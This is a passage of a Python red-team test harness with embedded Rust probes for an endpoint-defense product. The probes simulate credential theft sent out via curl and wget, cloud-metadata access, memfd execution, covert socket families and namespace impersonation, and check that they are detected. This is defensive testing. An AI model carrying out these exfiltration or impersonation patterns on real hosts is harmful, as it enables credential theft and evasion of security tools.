        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(950u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"r7wire");
        if matches!(kind, hearth_abi::Kind::Connect | hearth_abi::Kind::Sendmsg) {
            b[104..108].copy_from_slice(&dst);
            b[120..122].copy_from_slice(&port.to_le_bytes());
            b[122] = 2;
            b[123] = 6;
        }
        hearth_abi::Event::parse(&b).expect("valid r7 ev")
    }

    #[test]
    fn l5r7_1c_01_four_wire_frames_and_enforcement() {
        let mut wall = Wall::for_mesh_test();
        let ts = 37 * SECOND;
        let f_scr: &str = __F_SCR__;
        let f_hold: &str = __F_HOLD__;
        let f_num: &str = __F_NUM__;
        let f_str: &str = __F_STR__;
        let acc_scr = wall.apply_mesh_cue(1000, f_scr.as_bytes(), ts);
        let acc_hold = wall.apply_mesh_cue(1000, f_hold.as_bytes(), ts);
        let acc_num = wall.apply_mesh_cue(1000, f_num.as_bytes(), ts);
        let acc_str = wall.apply_mesh_cue(1000, f_str.as_bytes(), ts);

        let eng = wall.engine.as_mut().expect("engine");
        let dst_other_ip = Ipv4Addr::new(192, 0, 2, 99);
        let mk_ws = |pid: u32, start: u64, cookie: u64, dst: Ipv4Addr, port: u16, t: u64| hearth_abi::WallSample {
            ts: t, pid, uid: 1000, start, cgroup: 4, cookie, lineage: start ^ (u64::from(pid) << 32),
            dev: 7, ino: 950u64 + pid as u64, generation: 0, taint_flags: 0, zone_id: 0,
            remote: IpAddr::V4(dst), local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 7)),
            port, local_port: 53555, protocol: 6, seq: 0, ingress: false, tcp_flags: 0x18,
            payload_len: 1024, payload: Vec::new(),
        };

        let ex_scr = mk_ev(1000, 7510, 75100, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0);
        eng.exec_provenance(&ex_scr, "/usr/bin/git");
        eng.event(&ex_scr);
        eng.event(&mk_ev(1000, 7510, 75100, hearth_abi::Kind::Open, hearth_abi::Class::Credential, ts + 200, [0; 4], 0));
        eng.sample(&mk_ws(7510, 75100, 9011, Ipv4Addr::new(169, 254, 169, 254), 80, ts + SECOND));
        let mut trig_scr = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.mesh_egress_scrutiny") && d.level == hearth_wall::Level::Sever {
                trig_scr = true;
            }
        }

        eng.event(&mk_ev(1000, 7511, 75110, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.sample(&mk_ws(7511, 75110, 9012, dst_other_ip, 443, ts + SECOND));
        let mut trig_hold = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.mesh_egress_hold") && d.level == hearth_wall::Level::Sever {
                trig_hold = true;
            }
        }

        eng.event(&mk_ev(1000, 7512, 75120, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.event(&mk_ev(1000, 7512, 75120, hearth_abi::Kind::Connect, hearth_abi::Class::Tcp, ts + SECOND, [198, 51, 100, 71], 9443));
        let mut trig_num = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.watch_ioc") {
                trig_num = true;
            }
        }

        eng.event(&mk_ev(1000, 7513, 75130, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.event(&mk_ev(1000, 7513, 75130, hearth_abi::Kind::Connect, hearth_abi::Class::Tcp, ts + SECOND, [203, 0, 113, 97], 443));
        let mut trig_str = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.watch_ioc") {
                trig_str = true;
            }
        }

        let num_key_match = wall.has_mesh_watch_ioc(__NUM_HASH__u64, ts + SECOND);
        let str_ep_match = wall.has_mesh_watch_ioc(hearth_wall::watch_ioc_key(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 97)), 443), ts + SECOND);
        println!(
            "L5R7_RUST:L5R7-1C-01-WALL:{{\"acc_scr\":{},\"acc_hold\":{},\"acc_num\":{},\"acc_str\":{},\"trig_scr\":{},\"trig_hold\":{},\"trig_num\":{},\"trig_str\":{},\"num_key_match\":{},\"str_ep_match\":{}}}",
            acc_scr, acc_hold, acc_num, acc_str, trig_scr, trig_hold, trig_num, trig_str, num_key_match, str_ep_match
        );
    }

    #[test]
    fn l5r7_1d_01_rust_uid_boundary_matrix() {
        let ts = 17 * hearth_abi::SECOND;
        let mut acc = 0u32;
        for uid in [60000u32, 60001, 61999, 64000, 65500, 65533] {
            let mut b = [0u8; 128];
            b[..8].copy_from_slice(&ts.to_le_bytes());
            b[8..16].copy_from_slice(&77u64.to_le_bytes());
            b[24..32].copy_from_slice(&4u64.to_le_bytes());
            b[32..40].copy_from_slice(&99u64.to_le_bytes());
            b[48..52].copy_from_slice(&99u32.to_le_bytes());
            b[56..60].copy_from_slice(&7u32.to_le_bytes());
            b[60] = hearth_abi::Kind::Exec as u8;
            b[64] = hearth_abi::Class::MemfdExec as u8;
            b[68..72].copy_from_slice(&uid.to_le_bytes());
            b[72..77].copy_from_slice(b"r7uid");
            let Ok(ex) = hearth_abi::Event::parse(&b) else { continue; };
            let mut w = hearth_wall::Engine::new(hearth_wall::Mode::Autonomous);
            w.event(&ex);
            let s = hearth_abi::WallSample {
                ts: ts + hearth_abi::SECOND, pid: 99, uid, start: 77, cgroup: 4, cookie: 997,
                lineage: 77 ^ (99u64 << 32), dev: 7, ino: 99, generation: 0,
                taint_flags: hearth_abi::MEMFD, zone_id: 0,
                remote: IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254)),
                local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 7)),
                port: 80, local_port: 50555, protocol: 6, seq: 0, ingress: false, tcp_flags: 2,
                payload_len: 0, payload: Vec::new(),
            };
            w.sample(&s);
            let Some(dec) = w.pop() else { continue; };
            let plan = responses::Responses::default().plan(&dec, WallMode::Autonomous, ts + hearth_abi::SECOND, std::time::Duration::from_secs(10));
            if dec.level == hearth_wall::Level::Sever && plan.is_some_and(|p| p.action == WallAction::Deny && p.target.uid == uid) {
                acc += 1;
            }
        }
        let mut rej = 0u32;
        for uid in [0u32, 999, 65534, 65535] {
            let mut b = [0u8; 128];
            b[..8].copy_from_slice(&ts.to_le_bytes());
            b[8..16].copy_from_slice(&77u64.to_le_bytes());
            b[24..32].copy_from_slice(&4u64.to_le_bytes());
            b[32..40].copy_from_slice(&99u64.to_le_bytes());
            b[48..52].copy_from_slice(&99u32.to_le_bytes());
            b[56..60].copy_from_slice(&7u32.to_le_bytes());
            b[60] = hearth_abi::Kind::Exec as u8;
            b[64] = hearth_abi::Class::MemfdExec as u8;
            b[68..72].copy_from_slice(&uid.to_le_bytes());
            b[72..77].copy_from_slice(b"r7uid");
            if hearth_abi::Event::parse(&b).is_err() && !hearth_abi::is_user_uid(uid) {
                rej += 1;
            }
        }
        println!("L5R7_RUST:L5R7-1D-01:{{\"rust_acc\":{},\"rust_rej\":{}}}", acc, rej);
    }
}
'''
    return (
        tpl.replace("__F_SCR__", json.dumps(wire_frames.get("scrutiny", "")))
        .replace("__F_HOLD__", json.dumps(wire_frames.get("hold", "")))
        .replace("__F_NUM__", json.dumps(wire_frames.get("watch_ioc_num", "")))
        .replace("__F_STR__", json.dumps(wire_frames.get("watch_ioc_str", "")))
        .replace("__NUM_HASH__", str(num_peer_hash))
    )


RUST_WALL_R7_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r7_wall_probes {
    use super::*;
    use hearth_abi::{Class, Kind, INTERPRETER, SECOND, WALL_USER_IMAGE};
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_ev(uid: u32, pid: u32, start: u64, kind: Kind, class: Class, ts: u64, dst: [u8; 4], port: u16, fam: u8, proto: u8) -> Event {
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(850u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"r7wall");
        if matches!(kind, Kind::Connect | Kind::Sendmsg) {
            if fam == 2 {
                b[104..108].copy_from_slice(&dst);
                b[120..122].copy_from_slice(&port.to_le_bytes());
            }
            b[122] = fam;
            b[123] = proto;
        }
        Event::parse(&b).expect("valid r7 wall event")
    }

    fn mk_s(uid: u32, pid: u32, start: u64, cookie: u64, ts: u64, dst: Ipv4Addr, port: u16, len: u32, ingress: bool, taints: u32) -> WallSample {
        WallSample {
            ts, pid, uid, start, cgroup: 4, cookie, lineage: start ^ (u64::from(pid) << 32),
            dev: 7, ino: 850u64 + pid as u64, generation: 0, taint_flags: taints, zone_id: 0,
            remote: IpAddr::V4(dst), local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 7)),
            port, local_port: 53007, protocol: 6, seq: 0, ingress, tcp_flags: 0x18,
            payload_len: len, payload: Vec::new(),
        }
    }

    fn max_lvl(w: &mut Engine) -> Option<Level> {
        let mut best: Option<Level> = None;
        while let Some(d) = w.pop() {
            best = Some(best.map_or(d.level, |c| c.max(d.level)));
        }
        best
    }

    #[test]
    fn l5r7_1c_02_03_rc15_cred_exfil_and_8_benign_twins() {
        let ts0 = 27 * SECOND;
        let dst = Ipv4Addr::new(198, 51, 100, 87);
        let run_up = |path: &str, read_cred: bool, chunks: u64| -> String {
            let mut w = Engine::new(Mode::Autonomous);
            let ex = mk_ev(1000, 440, 4400, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex, path);
            w.event(&ex);
            let cls = if read_cred { Class::Credential } else { Class::Other };
            w.event(&mk_ev(1000, 440, 4400, Kind::Open, cls, ts0 + 1, [0; 4], 0, 0, 0));
            let mut best: Option<Level> = None;
            for k in 0..chunks {
                w.sample(&mk_s(1000, 440, 4400, 9401, ts0 + 10_000 + k * 1_000_000, dst, 443, 64 * 1024, false, 0));
                if let Some(l) = max_lvl(&mut w) {
                    best = Some(best.map_or(l, |c| c.max(l)));
                }
            }
            format!("{:?}", best)
        };
        let curl_3m = run_up("/usr/bin/curl", true, 48);
        let curl_10m = run_up("/usr/bin/curl", true, 160);
        let wget_3m = run_up("/usr/bin/wget", true, 48);
        let wget_10m = run_up("/usr/bin/wget", true, 160);

        let b_curl_6m = run_up("/usr/bin/curl", false, 96);
        let b_wget_6m = run_up("/usr/bin/wget", false, 96);
        let b_rsync = run_up("/usr/bin/rsync", true, 96);
        let b_firefox = run_up("/usr/lib/firefox/firefox", false, 96);
        let b_ssh = run_up("/usr/bin/ssh", false, 96);
        let b_openvpn = run_up("/usr/sbin/openvpn", false, 96);
        let b_cargo = run_up("/usr/bin/cargo", false, 96);
        let b_git = run_up("/usr/bin/git", false, 96);

        println!(
            "L5R7_RUST:L5R7-1C-02:{{\"curl_3m\":{:?},\"curl_10m\":{:?},\"wget_3m\":{:?},\"wget_10m\":{:?}}}",
            curl_3m, curl_10m, wget_3m, wget_10m
        );
        println!(
            "L5R7_RUST:L5R7-1C-03:{{\"curl\":{:?},\"wget\":{:?},\"rsync\":{:?},\"firefox\":{:?},\"ssh\":{:?},\"openvpn\":{:?},\"cargo\":{:?},\"git\":{:?}}}",
            b_curl_6m, b_wget_6m, b_rsync, b_firefox, b_ssh, b_openvpn, b_cargo, b_git
        );
    }

    #[test]
    fn l5r7_1d_02_03_uid_storm_and_covert_af() {
        let ts0 = 51 * SECOND;
        let dst = Ipv4Addr::new(198, 51, 100, 127);
        let run_storm = |num_lin: u64, per_lin: u64| -> (bool, String, String, String, Vec<String>) {
            let mut w = Engine::new(Mode::Autonomous);
            for k in 0..per_lin {
                for lin in 1..=num_lin {
                    w.flood.observe(1000, 0xB000 + lin, ts0 + (k * num_lin + lin) * 100);
                }
            }
            w.telemetry_flood_attributed(1000, 0, ts0 + SECOND);
            let loss = w.loss;

            w.event(&mk_ev(1000, 541, 5410, Kind::Exec, Class::Other, ts0 + 2 * SECOND, [0; 4], 0, 0, 0));
            w.sample(&mk_s(1000, 541, 5410, 9741, ts0 + 2 * SECOND + 5000, dst, 443, 1024, false, WALL_USER_IMAGE));
            let atk_unver = format!("{:?}", max_lvl(&mut w));

            let ex_py = mk_ev(1000, 542, 5420, Kind::Exec, Class::Interpreter, ts0 + 2 * SECOND, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex_py, "/usr/bin/python3");
            w.event(&ex_py);
            w.sample(&mk_s(1000, 542, 5420, 9742, ts0 + 2 * SECOND + 6000, dst, 443, 1024, false, INTERPRETER));
            let atk_py = format!("{:?}", max_lvl(&mut w));

            let ex_c = mk_ev(1000, 543, 5430, Kind::Exec, Class::Other, ts0 + 2 * SECOND, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex_c, "/usr/bin/curl");
            w.event(&ex_c);
            w.event(&mk_ev(1000, 543, 5430, Kind::Open, Class::Credential, ts0 + 2 * SECOND + 100, [0; 4], 0, 0, 0));
            w.sample(&mk_s(1000, 543, 5430, 9743, ts0 + 2 * SECOND + 7000, dst, 443, 1024, false, 0));
            let atk_curl = format!("{:?}", max_lvl(&mut w));

            let apps = [
                (641u32, "/usr/bin/rsync", 9841u64),
                (642, "/usr/bin/borg", 9842),
                (643, "/usr/bin/thunderbird", 9843),
                (644, "/usr/bin/git", 9844),
                (645, "/usr/lib/firefox/firefox", 9845),
                (646, "/usr/bin/ssh", 9846),
            ];
            let mut bres = Vec::new();
            for (pid, path, cookie) in apps {
                let st = 9300 + pid as u64;
                let bx = mk_ev(1000, pid, st, Kind::Exec, Class::Other, ts0 + 3 * SECOND, [0; 4], 0, 0, 0);
                w.exec_provenance(&bx, path);
                w.event(&bx);
                w.sample(&mk_s(1000, pid, st, cookie, ts0 + 3 * SECOND + 10_000, dst, 443, 1024, false, 0));
                bres.push(format!("{:?}", max_lvl(&mut w)));
            }
            (loss, atk_unver, atk_py, atk_curl, bres)
        };

        let s12 = run_storm(12, 12);
        let s90 = run_storm(90, 4);

        let mut covert_hits = 0u32;
        let mut wc = Engine::new(Mode::Autonomous);
        wc.event(&mk_ev(1000, 741, 7410, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0, 0));
        for (idx, fam) in [17u8, 40u8, 44u8].into_iter().enumerate() {
            let ev = mk_ev(1000, 741, 7410, Kind::Connect, Class::Udp, ts0 + (idx as u64 + 1) * 61 * SECOND, [0; 4], 0, fam, 0);
            wc.event(&ev);
            while let Some(d) = wc.pop() {
                if d.factors.contains(&"wall.covert_protocol") {
                    covert_hits += 1;
                    break;
                }
            }
        }

        println!(
            "L5R7_RUST:L5R7-1D-02:{{\"loss_12\":{},\"loss_90\":{},\"unver_12\":{:?},\"py_12\":{:?},\"curl_12\":{:?},\"unver_90\":{:?},\"py_90\":{:?},\"curl_90\":{:?},\"covert_hits\":{}}}",
            s12.0, s90.0, s12.1, s12.2, s12.3, s90.1, s90.2, s90.3, covert_hits
        );
        println!(
            "L5R7_RUST:L5R7-1D-03:{{\"b12\":{:?},\"b90\":{:?}}}",
            s12.4, s90.4
        );
    }
}
'''

RUST_MIRAGE_R7_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r7_mirage_probes {
    use super::*;
    use std::net::{IpAddr, Ipv6Addr};

    #[test]
    fn l5r7_1a_01_mirage_rc02_regression() {
        let eng = MirageEngine::new(SipKey::new(0x5566_7788_99AA_BBCC, 0xCCBB_AA99_8877_6655), PowerProfile::AcPower);
        let mut ok = true;
        for p in 0..6u16 {
            let src = IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 0xa0 + p));
            let dst = IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 7));
            let r = eng.build_synack(src, dst, 46000 + p, 443, 96, 150 * hearth_abi::SECOND).expect("reply");
            if r.window != r.persona.init_window || r.window == 16 {
                ok = false;
            }
        }
        println!("L5R7_RUST:L5R7-1A-01-MIRAGE:{{\"rc02_ok\":{}}}", ok);
    }
}
'''


def run_docker_rust_probes(
    kvm_1a_maps: dict[str, Any],
    kvm_1c_wire: dict[str, Any],
    host_userns: dict[str, Any],
) -> tuple[dict[str, dict[str, Any]], bool]:
    uid = os.getuid()
    gid = os.getgid()
    cargo_src = Path.home() / ".cargo"

    defenses_snip = _build_defenses_r7_snippet(kvm_1a_maps, host_userns)
    hearthd_wall_snip = _build_hearthd_wall_r7_snippet(
        kvm_1c_wire["frames"], int(kvm_1c_wire["num_peer_hash"])
    )

    with tempfile.TemporaryDirectory(prefix="l5r7_rust_snips_") as td:
        td_path = Path(td)
        (td_path / "wall_r7.rs").write_text(RUST_WALL_R7_PROBES, encoding="utf-8")
        (td_path / "mirage_r7.rs").write_text(RUST_MIRAGE_R7_PROBES, encoding="utf-8")
        (td_path / "defenses_r7.rs").write_text(defenses_snip, encoding="utf-8")
        (td_path / "hearthd_wall_r7.rs").write_text(hearthd_wall_snip, encoding="utf-8")

        script = (
            "set -e; "
            "rm -rf /tmp/l5r7_work && mkdir -p /tmp/l5r7_work; "
            "ln -s /repo/HearthAV/confinement /tmp/l5r7_work/confinement; "
            "cp -a /repo/HearthAV/core /tmp/l5r7_work/core; "
            "cat /snippets/wall_r7.rs >> /tmp/l5r7_work/core/crates/hearth-wall/src/lib.rs; "
            "cat /snippets/mirage_r7.rs >> /tmp/l5r7_work/core/crates/hearth-wall/src/inbound/mirage.rs; "
            "cat /snippets/defenses_r7.rs >> /tmp/l5r7_work/core/bins/hearthd/src/defenses.rs; "
            "cat /snippets/hearthd_wall_r7.rs >> /tmp/l5r7_work/core/bins/hearthd/src/wall.rs; "
            "cd /tmp/l5r7_work/core; "
            "cargo test --offline --locked -p hearth-wall --lib behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups; "
            "cargo test --offline --locked -p hearth-wall --lib l5r7_ -- --nocapture; "
            "cargo test --offline --locked -p hearthd --features live --bin hearthd l5r7_ -- --nocapture"
        )
        cmd = [
            "docker", "run", "--rm", "--network", "none",
            "-u", f"{uid}:{gid}",
            "-v", f"{REPO_ROOT}:/repo:ro",
            "-v", f"{td_path}:/snippets:ro",
            "-v", f"{cargo_src}:/opt/cargo_ro:ro",
            "-e", "CARGO_HOME=/opt/cargo_ro",
            "-e", "CARGO_TARGET_DIR=/tmp/target",
            "hearthav-lab:phase3",
            "sh", "-c", script,
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=420)
        if proc.returncode != 0:
            raise RuntimeError(f"Docker Rust Law 5 R7 failed (rc={proc.returncode}):\n{proc.stdout[-2500:]}\n{proc.stderr[-2500:]}")

    parsed: dict[str, dict[str, Any]] = {}
    for line in proc.stdout.splitlines():
        if line.startswith("L5R7_RUST:"):
            _, pid, payload_json = line.split(":", 2)
            parsed[pid] = json.loads(payload_json)
    backup_test_ok = "behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups ... ok" in proc.stdout
    return parsed, backup_test_ok


# ---------------------------------------------------------------------------
# New Root Cause Registry (Populated Exclusively from Empirically Broken Probes)
# ---------------------------------------------------------------------------
def build_new_root_causes(results: dict[str, dict[str, Any]]) -> list[dict[str, Any]]:
    new_rcs: list[dict[str, Any]] = []
    for pid, r in results.items():
        if not r["defended"] and r.get("new_rc_detail"):
            new_rcs.append(r["new_rc_detail"])
    return new_rcs


def main() -> int:
    ap = argparse.ArgumentParser(description="Quiet Shield v1 Independent Red-Team Suite — Law 5 Round 7 (Law5-R7)")
    ap.add_argument("--kvm-worker", action="store_true", help="Internal mode: execute KVM-side probes and emit JSON")
    ap.add_argument("--output", default=str(DEFAULT_REPORT_PATH), help="Output JSON report path")
    args = ap.parse_args()

    if args.kvm_worker:
        res = run_kvm_worker()
        print("L5R7_KVM_JSON:" + json.dumps(res, sort_keys=True))
        return 0

    probes = build_probe_catalog()
    overlap, prior_checked = verify_zero_sha256_overlap_366(probes)
    print(f"[Law5-R7] Catalog built: {len(probes)} probes | SHA-256 overlap with {prior_checked} prior items (240+32+26+20+18+16+14): {overlap}")

    print("[Law5-R7] Running Modalities 1 & 2: Host Python + Host Linux unprivileged userns + Live Compiled Host Rust defenses.rs...")
    py_shared = run_host_python_probes()
    host_userns = py_shared["host_userns"]

    print("[Law5-R7] Running Modality 3: Host C11 harnesses (real 3-arg sensor.bpf.c, self.bpf.c)...")
    c11_shared = run_host_c11_probes()

    print("[Law5-R7] Running Modality 4: Air-gapped Linux 6.8 KVM worker via vm_runner.py...")
    kvm_cmd = [
        sys.executable,
        str(HEARTH_ROOT / "tests/vm/hearthshell_vm_lab/vm_runner.py"),
        "exec",
        "--timeout", "120",
        "--cmd", "python3 -B /workspace/research/quiet_shield_v1/redteam/run_rt_law5_r7.py --kvm-worker",
    ]
    kvm_proc = subprocess.run(kvm_cmd, cwd=REPO_ROOT, capture_output=True, text=True, timeout=180)
    kvm_line = next((ln for ln in kvm_proc.stdout.splitlines() if ln.startswith("L5R7_KVM_JSON:")), None)
    if kvm_proc.returncode != 0 or kvm_line is None:
        raise RuntimeError(f"KVM Law5-R7 worker failed (rc={kvm_proc.returncode}):\n{kvm_proc.stdout[-2000:]}\n{kvm_proc.stderr[-2000:]}")
    kvm_res = json.loads(kvm_line.split("L5R7_KVM_JSON:", 1)[1])
    kvm_1a_maps = kvm_res.pop("_kvm_1a_maps")
    kvm_1c_wire = kvm_res.pop("_kvm_1c_wire")

    print("[Law5-R7] Running Modality 5: Offline Docker Rust probes (hearthav-lab:phase3, /repo:ro, --network none)...")
    rust_parsed, backup_test_ok = run_docker_rust_probes(kvm_1a_maps, kvm_1c_wire, host_userns)

    all_results: dict[str, dict[str, Any]] = {}
    all_results.update(kvm_res)

    # Combine Host Python 3-manifest parity into L5R7-1E-02
    e02 = all_results["L5R7-1E-02"]
    e02_ok = bool(e02["passed"]) and bool(py_shared["rc10_manifests_ok"])
    all_results["L5R7-1E-02"] = {
        "defended": e02_ok,
        "passed": e02_ok,
        "root_cause_id": None if e02_ok else "RC-10",
        "evidence": f"{e02['evidence']}, all_3_manifests_byte_match={py_shared['rc10_manifests_ok']}.",
    }

    # --- Assemble Workstream 1A ---
    r1a01 = rust_parsed["L5R7-1A-01"]
    r_mir = rust_parsed["L5R7-1A-01-MIRAGE"]
    r1a03 = rust_parsed["L5R7-1A-03"]
    h_conf = host_userns["conf_bind"]
    r26 = host_userns["rc26_live"]
    hr = r26["host_rust"]
    kvm_1a_rogues = bool(kvm_1a_maps["rogue_space_lines"]) and bool(kvm_1a_maps["rogue_cr_lines"])

    makedev_ok = (r1a01["makedev_matches"] == 8)
    rc25_core_ok = (
        makedev_ok
        and kvm_1a_rogues
        and bool(hr["desk_bind_rejected"])
        and bool(r1a01["rej_live_conf_bind"])
        and bool(r1a01["rej_mismatch_ino"])
        and bool(r1a01["rej_mismatch_dev_maj"])
        and bool(r1a01["rej_mismatch_dev_min"])
        and bool(r1a01["rej_zero_ino"])
        and bool(r1a01["rej_hardlink"])
        and bool(r1a01["rej_space"])
        and bool(r1a01["rej_cr"])
    )
    rc27_host_ok = (
        int(hr["rc27_rejected"]) == int(hr["rc27_total"])
        and int(hr["rc27_total"]) == 28
        and bool(hr["split_checks_ok"])
        and bool(hr["wrapped_plain_accepted"])
        and bool(hr["wrapped_4lib_accepted"])
    )
    rc27_docker_ok = (
        int(r1a01["rc27_rejected"]) == int(r1a01["rc27_total"])
        and int(r1a01["rc27_total"]) == 28
        and bool(r1a03["docker_wrapped_plain_accepted"])
        and bool(r1a03["docker_wrapped_4lib_accepted"])
    )
    rc27_ok = rc27_host_ok and rc27_docker_ok
    rc12_ok = bool(r1a01["env_over_none"]) and bool(r1a01["env_vars_rej"]) and bool(r1a01["tracer_rej"]) and bool(r1a01["sym_chain_ok"])
    reg_1a_ok = rc12_ok and bool(r1a01["rc01_ok"]) and bool(r_mir["rc02_ok"]) and bool(py_shared["rc03_ok"]) and bool(py_shared["rc11_ok"])
    def_1a01 = rc27_ok and rc25_core_ok and reg_1a_ok
    all_results["L5R7-1A-01"] = {
        "defended": def_1a01,
        "passed": def_1a01,
        "rc27_ok": rc27_ok,
        "rc25_core_ok": rc25_core_ok,
        "rc12_ok": rc12_ok,
        "root_cause_id": None if def_1a01 else ("RC-27" if not rc27_ok else ("RC-25" if not rc25_core_ok else "RC-12")),
        "evidence": (
            f"RC-27 fail-closed /proc/<pid>/maps matrix: HostRust={hr['rc27_rejected']}/{hr['rc27_total']} "
            f"(failed={hr['rc27_failed']}, split_ok={hr['split_checks_ok']}, blank_wrapped_real_0fp={hr['wrapped_plain_accepted']}/{hr['wrapped_4lib_accepted']}), "
            f"DockerRust={r1a01['rc27_rejected']}/{r1a01['rc27_total']} (failed={r1a01['rc27_failed']}, blank_wrapped_real_0fp={r1a03['docker_wrapped_plain_accepted']}/{r1a03['docker_wrapped_4lib_accepted']}); "
            f"RC-25/RC-24 libhs_confinement.so: linux_makedev={r1a01['makedev_matches']}/8, live Host CLONE_NEWUSER|CLONE_NEWNS bind-mount "
            f"(good_ino={h_conf['good_ino']} vs evil_ino={h_conf['evil_ino']}, deleted={h_conf['contains_deleted']}) rejected HostRust={hr['desk_bind_rejected']}/DockerRust={r1a01['rej_live_conf_bind']}, "
            f"mismatch_ino={r1a01['rej_mismatch_ino']}, dev_maj={r1a01['rej_mismatch_dev_maj']}, dev_min={r1a01['rej_mismatch_dev_min']}, "
            f"zero_ino={r1a01['rej_zero_ino']}, hardlink={r1a01['rej_hardlink']}, kvm_space={r1a01['rej_space']}, kvm_cr={r1a01['rej_cr']}; "
            f"1A regressions: RC-12={rc12_ok}, RC-01={r1a01['rc01_ok']}, RC-02={r_mir['rc02_ok']}, RC-03={py_shared['rc03_ok']}, RC-11={py_shared['rc11_ok']}."
        ),
    }

    dc = r26["diff_causal"]
    sq = r26["seqpacket"]
    pscan = r26["py_scan"]
    rust_rc26_ok = (
        bool(hr["self_same_ns"])
        and (not bool(hr["plain_same_ns"]))
        and (not bool(hr["plain_verified"]))
        and (not bool(hr["ctor_same_ns"]))
        and (not bool(hr["ctor_verified"]))
    )
    py_immune_rc26_ok = (
        (not bool(r26["py_immune_plain"]))
        and (not bool(r26["py_immune_ctor"]))
        and (not bool(sq.get("immune_conn_verified", True)))
        and bool(sq.get("uid_not_zero"))
        and bool(dc["immune_same_ns_true"])
        and bool(dc["immune_child_ns_false"])
    )
    py_selfid_rc26_ok = (
        (not bool(r26["py_selfid_plain"]))
        and (not bool(r26["py_selfid_ctor"]))
        and bool(dc["selfid_same_ns_true"])
        and bool(dc["selfid_child_ns_false"])
    )
    py_scan_h12_ok = (
        (not bool(pscan["plain_int"]))
        and (not bool(pscan["plain_path"]))
        and (not bool(pscan["ctor_int"]))
        and (not bool(pscan["ctor_path"]))
        and (not bool(pscan["self_int"]))
        and (not bool(pscan["self_path"]))
        and bool(dc["scan_same_ns_int_true"])
        and bool(dc["scan_child_ns_int_false"])
        and bool(dc["scan_same_ns_path_true"])
        and bool(dc["scan_child_ns_path_false"])
    )
    def_1a02 = (
        bool(r26["ctor_ran"])
        and bool(r26["exe_dev_ino_match"])
        and bool(r26["user_ns_differs"])
        and rust_rc26_ok
        and py_immune_rc26_ok
        and py_selfid_rc26_ok
        and py_scan_h12_ok
    )
    all_results["L5R7-1A-02"] = {
        "defended": def_1a02,
        "passed": def_1a02,
        "root_cause_id": None if def_1a02 else "RC-26",
        "evidence": (
            f"Live Host CLONE_NEWUSER|CLONE_NEWNS bind-mount ctor over {r26['target_dso']} "
            f"({r26['ctor_line']}, exe_dev_ino_match={r26['exe_dev_ino_match']}, "
            f"parent_ns={r26['parent_user_ns']} != child_ns={r26['ctor_user_ns']}, "
            f"SO_PEERCRED uid_not_zero={sq.get('uid_not_zero')} peer_uid={sq.get('peer_uid')}): "
            f"1) Host Rust same_user_namespace(self={hr['self_same_ns']}, plain={hr['plain_same_ns']}, ctor={hr['ctor_same_ns']}), "
            f"is_verified_alerts_peer(plain={hr['plain_verified']}, ctor={hr['ctor_verified']}); "
            f"2) Python hearth_immune_ipc.is_verified_control_peer(plain={r26['py_immune_plain']}, ctor={r26['py_immune_ctor']}, "
            f"seqpacket={sq.get('immune_conn_verified')}, diff_same={dc['immune_same_ns_true']}/child_rej={dc['immune_child_ns_false']}); "
            f"3) Python self_identity.is_hearthav_process(plain={r26['py_selfid_plain']}, ctor={r26['py_selfid_ctor']}, "
            f"diff_same={dc['selfid_same_ns_true']}/child_rej={dc['selfid_child_ns_false']}); "
            f"4) H12 Python self_identity.is_hearthav_scan_process(plain_int={pscan['plain_int']}, plain_path={pscan['plain_path']}, "
            f"ctor_int={pscan['ctor_int']}, ctor_path={pscan['ctor_path']}, self_int={pscan['self_int']}, self_path={pscan['self_path']}, "
            f"diff_same_int={dc['scan_same_ns_int_true']}/child_int_rej={dc['scan_child_ns_int_false']}, "
            f"diff_same_path={dc['scan_same_ns_path_true']}/child_path_rej={dc['scan_child_ns_path_false']})."
        ),
    }

    hp_stats = host_userns["host_verbatim_plain_stats"]
